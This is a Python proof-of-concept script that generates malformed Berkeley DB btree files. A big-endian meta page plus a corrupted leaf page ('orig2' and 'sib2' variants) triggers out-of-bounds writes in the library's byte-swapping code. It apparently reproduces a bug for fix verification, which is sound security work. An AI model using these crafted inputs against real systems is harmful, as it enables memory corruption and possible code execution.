#!/usr/bin/env python3
"""Regenerate the crafted cross-endian db2 btree DB files from the native DB
in ./valid/db.  Usage: python3 gen_poc.py valid/db out_dir"""
import os, struct, sys

psize = 4096
def be32(v):
    return struct.pack('>I', v)

def build(native, mode):
    data = bytearray(open(native, 'rb').read())
    assert len(data) >= 2 * psize
    # Meta page, big-endian on disk: bt_open() sees a foreign magic, sets
    # B_NEEDSWAP, then byte-swaps the fields back to native values.
    data[0:24] = be32(0x53162) + be32(3) + be32(psize) + be32(0) + be32(1) + be32(0)
    page = bytearray(psize)
    if mode == 'orig2':
        # P_BLEAF, invalid lower=0: pre-fix NEXTINDEX underflows to ~65526,
        # the linp swap loop walks far past the page buffer (OOB write).
        hdr = be32(1) + be32(0) + be32(0) + be32(2) + struct.pack('>H', 0) + struct.pack('>H', psize)
        page[0:len(hdr)] = hdr
        page[20:22] = struct.pack('>H', 0)
    elif mode == 'sib2':
        # P_BLEAF, valid lower (one entry) and an in-page item offset, but
        # BLEAF.ksize is huge and P_BIGDATA is set: p += ksize then
        # P_32_SWAP(p) writes 4 bytes at page + ksize + 9.
        hdr = be32(1) + be32(0) + be32(0) + be32(2) + struct.pack('>H', 22) + struct.pack('>H', psize)
        page[0:len(hdr)] = hdr
        page[20:22] = struct.pack('>H', 0x100)
        page[0x100:0x104] = struct.pack('>I', 0x40000000)  # ksize after swap
        page[0x104:0x108] = struct.pack('>I', 0)
        page[0x108] = 0x01                                # P_BIGDATA
    else:
        raise SystemExit('mode must be orig2 or sib2')
    data[psize:2 * psize] = page
    return bytes(data)

if __name__ == '__main__':
    native, outdir = sys.argv[1], sys.argv[2]
    for mode in ('orig2', 'sib2'):
        blob = build(native, mode)
        path = os.path.join(outdir, 'db_%s.bin' % mode)
        open(path, 'wb').write(blob)
        print('%s %d' % (path, len(blob)))
